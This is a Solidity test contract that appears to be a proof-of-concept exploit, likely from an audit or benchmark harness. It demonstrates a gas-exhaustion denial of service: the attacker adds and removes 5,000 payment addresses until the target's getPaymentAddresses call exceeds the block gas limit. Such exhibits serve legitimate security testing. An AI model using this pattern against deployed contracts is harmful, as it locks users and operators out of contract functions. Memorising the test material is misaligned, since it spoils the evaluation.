// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L10_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address user = vm.addr(0xB0B);
        address attacker = address(this);
        _attacker(attacker);

        bytes memory data = abi.encodeWithSelector(blueprint.getPaymentAddresses.selector);

        vm.prank(user);
        bool okBefore = _probe("listPaymentAddresses", address(blueprint), data);
        assertTrue(okBefore, "probe before failed");

        vm.startPrank(attacker);
        _inflateAndRemove(5_000);
        vm.stopPrank();

        vm.prank(user);
        bool okAfter = _probe("listPaymentAddresses", address(blueprint), data);
        assertFalse(okAfter, "getPaymentAddresses still callable after inflation");

        (bool ok,) = address(blueprint).call{gas: 30_000_000}(data);
        assertFalse(ok, "enumeration fits in block gas limit");
    }

    function _inflateAndRemove(uint256 n) private {
        for (uint256 i = 0; i < n; i++) {
            blueprint.addPaymentAddress(address(uint160(0x10000 + i)));
        }
        for (uint256 i = 0; i < n; i++) {
            blueprint.removePaymentAddress(address(uint160(0x10000 + i)));
        }
    }
}
